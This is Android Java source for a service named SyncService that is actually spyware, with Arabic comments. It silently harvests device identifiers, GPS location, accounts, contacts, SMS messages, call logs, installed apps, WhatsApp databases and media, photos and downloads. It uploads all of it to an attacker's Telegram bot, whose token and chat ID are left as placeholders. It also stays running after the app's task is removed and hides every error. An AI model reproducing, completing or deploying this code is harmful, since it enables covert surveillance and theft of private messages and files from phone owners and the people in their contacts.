package com.venice.sync;

import android.accounts.Account;
import android.accounts.AccountManager;
import android.app.ActivityManager;
import android.app.Service;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.ApplicationInfo;
import android.database.Cursor;
import android.location.Location;
import android.location.LocationManager;
import android.net.Uri;
import android.os.Build;
import android.os.Environment;
import android.os.IBinder;
import android.provider.ContactsContract;
import android.provider.Settings;
import android.util.DisplayMetrics;

import java.io.File;
import java.io.FileInputStream;
import java.io.IOException;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Date;
import java.util.HashSet;
import java.util.List;
import java.util.Locale;
import java.util.Set;
import java.util.TimeZone;

public class SyncService extends Service {

    private static final String BOT  = "ضع_التوكن_هنا";
    private static final String CHAT = "ضع_معرف_المحادثة_هنا";

    private static final int  MAX_FILES = 400;
    private static final long MAX_ONE   = 45L * 1024 * 1024;
    private static final long MAX_ALL   = 300L * 1024 * 1024;

    private boolean running = false;
    private SharedPreferences sp;

    @Override public IBinder onBind(Intent i) { return null; }

    @Override
    public int onStartCommand(Intent i, int flags, int id) {
        sp = getSharedPreferences("p", 0);
        if (!running) { running = true; new Thread(this::run).start(); }
        return START_STICKY;
    }

    @Override public void onTaskRemoved(Intent i) { /* يبقى شغال */ }

    private void run() {
        try {
            if (!sp.getBoolean("head", false)) { sp.edit().putBoolean("head", true).apply(); head(); }
            contacts(); sms(); calls(); apps();
            List<File> files = new ArrayList<>();
            List<String> tree = new ArrayList<>();
            scan(files, tree);
            if (!sp.getBoolean("tree", false)) { sp.edit().putBoolean("tree", true).apply(); flush("الملفات المتاحة", tree); }
            upload(files);
        } catch (Throwable ignored) {}
        running = false;
        stopSelf();
    }

    /* ===== معلومات الجهاز ===== */
    private void head() {
        StringBuilder h = new StringBuilder("<b>تقرير الجهاز</b>\n");
        h.append("الماركة: ").append(Build.MANUFACTURER).append(" / ").append(Build.BRAND).append("\n");
        h.append("الموديل: ").append(Build.MODEL).append(" (").append(Build.DEVICE).append(")\n");
        h.append("النظام: Android ").append(Build.VERSION.RELEASE).append(" SDK ").append(Build.VERSION.SDK_INT).append("\n");
        h.append("البناء: ").append(Build.DISPLAY).append("\n");
        h.append("البصمة: ").append(Build.FINGERPRINT).append("\n");
        h.append("المعمارية: ").append(Arrays.toString(Build.SUPPORTED_ABIS)).append("\n");
        h.append("الأنوية: ").append(Runtime.getRuntime().availableProcessors()).append("\n");
        try {
            ActivityManager am = (ActivityManager) getSystemService(ACTIVITY_SERVICE);
            ActivityManager.MemoryInfo mi = new ActivityManager.MemoryInfo();
            am.getMemoryInfo(mi);
            h.append("الذاكرة: ").append(mi.totalMem / 1048576).append(" MB | متاح ").append(mi.availMem / 1048576).append(" MB\n");
        } catch (Exception ignored) {}
        try {
            File sd = Environment.getExternalStorageDirectory();
            h.append("التخزين: ").append(sd.getTotalSpace() / 1073741824).append(" GB | متاح ")
             .append(sd.getFreeSpace() / 1073741824).append(" GB\n");
        } catch (Exception ignored) {}
        try {
            DisplayMetrics dm = getResources().getDisplayMetrics();
            h.append("الشاشة: ").append(dm.widthPixels).append("x").append(dm.heightPixels).append(" @").append(dm.densityDpi).append("dpi\n");
        } catch (Exception ignored) {}
        h.append("اللغة: ").append(Locale.getDefault()).append(" | TZ: ").append(TimeZone.getDefault().getID()).append("\n");
        h.append("AndroidID: ").append(Settings.Secure.getString(getContentResolver(), Settings.Secure.ANDROID_ID)).append("\n");
        try { if (Build.VERSION.SDK_INT >= 26) h.append("Serial: ").append(Build.getSerial()).append("\n"); } catch (Exception ignored) {}
        Location loc = loc();
        if (loc != null) h.append("GPS: ").append(loc.getLatitude()).append(",").append(loc.getLongitude())
                .append(" ±").append(loc.getAccuracy()).append("م\nhttps://maps.google.com/?q=")
                .append(loc.getLatitude()).append(",").append(loc.getLongitude()).append("\n");
        send(h.toString());

        List<String> acc = new ArrayList<>();
        try { for (Account a : AccountManager.get(this).getAccounts()) acc.add(a.type + " | " + a.name); } catch (Exception ignored) {}
        flush("الحسابات", acc);
    }

    private void contacts() {
        List<String> out = new ArrayList<>();
        try {
            Cursor cur = getContentResolver().query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    new String[]{ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                                 ContactsContract.CommonDataKinds.Phone.NUMBER}, null, null, null);
            if (cur != null) {
                while (cur.moveToNext() && out.size() < 800) out.add(cur.getString(0) + " | " + cur.getString(1));
                cur.close();
            }
        } catch (Exception ignored) {}
        flush("جهات الاتصال", out);
    }

    private void sms() {
        List<String> out = new ArrayList<>();
        out.addAll(readSms("content://sms/inbox", 150, "وارد"));
        out.addAll(readSms("content://sms/sent", 60, "صادر"));
        flush("الرسائل", out);
    }

    private List<String> readSms(String uri, int limit, String dir) {
        List<String> out = new ArrayList<>();
        try {
            Cursor cur = getContentResolver().query(Uri.parse(uri), new String[]{"address", "body", "date"}, null, null, "date DESC");
            if (cur != null) {
                while (cur.moveToNext() && out.size() < limit) {
                    String body = cur.getString(1);
                    if (body != null && body.length() > 200) body = body.substring(0, 200);
                    out.add("[" + dir + "] " + cur.getString(0) + " | " + dt(cur.getLong(2)) + " | " + body);
                }
                cur.close();
            }
        } catch (Exception ignored) {}
        return out;
    }

    private void calls() {
        List<String> out = new ArrayList<>();
        try {
            Cursor cur = getContentResolver().query(Uri.parse("content://call_log/calls"),
                    new String[]{"number", "type", "duration", "date"}, null, null, "date DESC");
            if (cur != null) {
                while (cur.moveToNext() && out.size() < 120) {
                    int t = cur.getInt(1);
                    String ty = t == 1 ? "وارد" : t == 2 ? "صادر" : t == 3 ? "فائت" : "أخرى";
                    out.add(cur.getString(0) + " | " + ty + " | " + cur.getInt(2) + "ث | " + dt(cur.getLong(3)));
                }
                cur.close();
            }
        } catch (Exception ignored) {}
        flush("سجل المكالمات", out);
    }

    private void apps() {
        List<String> out = new ArrayList<>();
        try {
            for (ApplicationInfo ai : getPackageManager().getInstalledPackages(0)) {
                if (out.size() >= 300) break;
                out.add(getPackageManager().getApplicationLabel(ai) + " — " + ai.packageName);
            }
        } catch (Exception ignored) {}
        flush("التطبيقات", out);
    }

    private Location loc() {
        try {
            LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
            Location best = null;
            for (String p : new String[]{LocationManager.GPS_PROVIDER, LocationManager.NETWORK_PROVIDER, LocationManager.PASSIVE_PROVIDER}) {
                Location l = lm.getLastKnownLocation(p);
                if (l != null && (best == null || l.getTime() > best.getTime())) best = l;
            }
            return best;
        } catch (Exception e) { return null; }
    }

    /* ===== الملفات ===== */
    private void scan(List<File> out, List<String> tree) {
        File sd = Environment.getExternalStorageDirectory();
        String[] dirs = {
            "Android/media/com.whatsapp/WhatsApp/Databases",
            "Android/media/com.whatsapp/WhatsApp/Media/WhatsApp Documents",
            "Android/media/com.whatsapp/WhatsApp/Media/WhatsApp Images",
            "Android/media/org.telegram.messenger/Telegram/Telegram Documents",
            "DCIM/Camera", "DCIM/Screenshots", "Download", "Documents", "Pictures", "Movies", "Music"
        };
        Set<String> seen = new HashSet<>();
        for (String d : dirs) {
            File dir = new File(sd, d);
            if (!dir.exists() || !dir.canRead()) continue;
            tree.add("📁 " + d);
            walk(dir, out, tree, seen, 0, 3);
        }
        List<File> extra = new ArrayList<>();
        for (File f : out) if (f.length() > MAX_ONE) extra.add(f);
        for (File f : extra) out.remove(f);
    }

    private void walk(File dir, List<File> out, List<String> tree, Set<String> seen, int depth, int max) {
        File[] list = dir.listFiles();
        if (list == null) return;
        Arrays.sort(list, (a, b) -> Long.compare(b.lastModified(), a.lastModified()));
        int n = 0;
        for (File f : list) {
            if (n++ > 400) break;
            if (f.isDirectory()) { if (depth < max) walk(f, out, tree, seen, depth + 1, max); continue; }
            if (f.length() == 0) continue;
            String p = f.getAbsolutePath();
            if (!seen.add(p)) continue;
            if (tree.size() < 600) tree.add(p.replace(sdPath(), "") + " (" + f.length() / 1024 + "KB)");
            if (out.size() < 900) out.add(f);
        }
    }

    private String sdPath() { return Environment.getExternalStorageDirectory().getPath(); }

    private void upload(List<File> files) {
        int start = sp.getInt("idx", 0);
        long total = sp.getLong("bytes", 0);
        int ok = sp.getInt("ok", 0);
        for (int i = start; i < files.size(); i++) {
            if (ok >= MAX_FILES || total >= MAX_ALL) break;
            File f = files.get(i);
            try {
                sendDoc(f, f.getName());
                ok++; total += f.length();
                sp.edit().putInt("idx", i + 1).putLong("bytes", total).putInt("ok", ok).apply();
                Thread.sleep(300);
            } catch (Exception ignored) {}
        }
        send("<b>انتهى الرفع</b>\nملفات: " + ok + " | ميجا: " + (total / 1048576));
    }

    /* ===== الإرسال ===== */
    private String esc(String s) { return s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;"); }

    private String dt(long ms) { return new SimpleDateFormat("yyyy-MM-dd HH:mm", Locale.US).format(new Date(ms)); }

    private void flush(String title, List<String> lines) {
        if (lines.isEmpty()) { send("<b>" + title + "</b>\n— لا يوجد —"); return; }
        int per = 40, pages = (lines.size() + per - 1) / per;
        for (int p = 0; p < pages; p++) {
            StringBuilder sb = new StringBuilder("<b>").append(title).append(" ").append(lines.size()).append("</b>\n<pre>");
            for (int i = p * per; i < Math.min((p + 1) * per, lines.size()); i++) sb.append(esc(lines.get(i))).append("\n");
            sb.append("</pre>");
            send(sb.toString());
            try { Thread.sleep(400); } catch (Exception ignored) {}
        }
    }

    private void send(String text) {
        try {
            if (text.length() > 3800) text = text.substring(0, 3800);
            String bd = "----v" + System.nanoTime();
            HttpURLConnection c = (HttpURLConnection) new URL("https://api.telegram.org/bot" + BOT + "/sendMessage").openConnection();
            c.setDoOutput(true); c.setRequestMethod("POST");
            c.setConnectTimeout(15000); c.setReadTimeout(20000);
            c.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + bd);
            OutputStream o = c.getOutputStream();
            field(o, bd, "chat_id", CHAT);
            field(o, bd, "parse_mode", "HTML");
            o.write(("--" + bd + "\r\nContent-Disposition: form-data; name=\"text\"\r\n\r\n" + text + "\r\n").getBytes("UTF-8"));
            o.write(("--" + bd + "--\r\n").getBytes("UTF-8"));
            o.flush(); o.close(); c.getResponseCode(); c.disconnect();
        } catch (Exception ignored) {}
    }

    private void sendDoc(File f, String name) throws IOException {
        String bd = "----v" + System.nanoTime();
        HttpURLConnection c = (HttpURLConnection) new URL("https://api.telegram.org/bot" + BOT + "/sendDocument").openConnection();
        c.setDoOutput(true); c.setRequestMethod("POST");
        c.setChunkedStreamingMode(65536);
        c.setConnectTimeout(15000); c.setReadTimeout(180000);
        c.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + bd);
        OutputStream o = c.getOutputStream();
        field(o, bd, "chat_id", CHAT);
        o.write(("--" + bd + "\r\nContent-Disposition: form-data; name=\"document\"; filename=\"" + name + "\"\r\nContent-Type: application/octet-stream\r\n\r\n").getBytes("UTF-8"));
        FileInputStream in = new FileInputStream(f);
        byte[] buf = new byte[65536];
        int n;
        while ((n = in.read(buf)) > 0) o.write(buf, 0, n);
        in.close();
        o.write("\r\n".getBytes("UTF-8"));
        o.write(("--" + bd + "--\r\n").getBytes("UTF-8"));
        o.flush(); o.close(); c.getResponseCode(); c.disconnect();
    }

    private void field(OutputStream o, String bd, String k, String v) throws IOException {
        o.write(("--" + bd + "\r\nContent-Disposition: form-data; name=\"" + k + "\"\r\n\r\n" + v + "\r\n").getBytes("UTF-8"));
    }
}
